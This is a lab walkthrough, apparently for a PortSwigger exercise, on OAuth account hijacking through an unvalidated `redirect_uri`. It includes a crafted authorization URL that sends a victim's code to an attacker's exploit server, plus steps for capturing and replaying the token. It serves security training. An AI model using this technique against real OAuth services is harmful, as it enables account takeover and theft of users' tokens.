# Lab: OAuth Account Hijacking via redirect_uri

**Category:** OAuth Authentication
**Difficulty:** Practitioner
**Lab link:** https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri

## Overview

During the OAuth authorization flow, the client application specifies a
`redirect_uri` telling the OAuth provider where to send the user back to
(along with their authorization code or access token) after they
approve/log in. This lab's OAuth provider does **not** strictly validate
that `redirect_uri` matches the client's registered, legitimate callback
URL — allowing an attacker to substitute their own domain. If a victim
(who is already logged in to the OAuth provider) is tricked into
following a crafted authorization link with this malicious
`redirect_uri`, their authorization code/token gets delivered straight to
the attacker's server instead of the real client application.

## Vulnerability Point Identified

- **Parameter:** `redirect_uri` in the OAuth authorization request sent
  to the provider, e.g.:
  ```
  GET /auth?client_id=...&redirect_uri=https://client-app.com/oauth-callback&response_type=code&...
  ```

## Analysis

1. Trigger the "Log in with social media" flow yourself and capture the
   full authorization request sent to the OAuth provider, noting the
   `redirect_uri` parameter and the rest of the request's structure.

2. Confirm the provider doesn't properly validate `redirect_uri` by
   submitting the same request with the value changed to an arbitrary
   domain (e.g. the lab's exploit server) and observing the provider
   still proceeds without an error.

![alt text](screenshots/2.1.png)

3. Craft a malicious authorization URL pointing `redirect_uri` at your
   exploit server:
   ```
   https://oauth-YOUR-LAB-ID.web-security-academy.net/auth?client_id=YOUR-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/&response_type=code&scope=openid%20profile%20email
   ```

![alt text](screenshots/2.2.png)

4. Host a page on the exploit server that will capture and log whatever
   the OAuth provider sends back (the authorization code, or if using the
   implicit flow, the access token appearing in the URL fragment —
   requiring a small script to read `location.hash` and send it
   somewhere retrievable, since fragments aren't included in standard
   server access logs).

![alt text](screenshots/2.3.png)

5. Deliver the malicious link to the victim 

6. Once the victim (already logged in to the OAuth provider) follows the
   link and approves/completes the flow, their authorization code/token
   is sent to your exploit server instead of the legitimate client.
   Check your exploit server's log for the captured value.

![alt text](screenshots/2.4.png)

7. Use the captured code/token against the **legitimate** client
   application's own callback endpoint to complete the login 

## Result

The lab is solved once you successfully log in to the client application
as the victim user (e.g. `administrator`) using their hijacked
authorization code/token. PortSwigger marks the lab as **Solved**.

![alt text](screenshots/2.5.png)

## Key Concepts

- **`redirect_uri` is a critical, security-sensitive parameter:** It
  determines where the most sensitive part of the OAuth flow — the
  authorization code or access token — gets delivered; any laxity in
  validating it directly enables hijacking the entire flow.
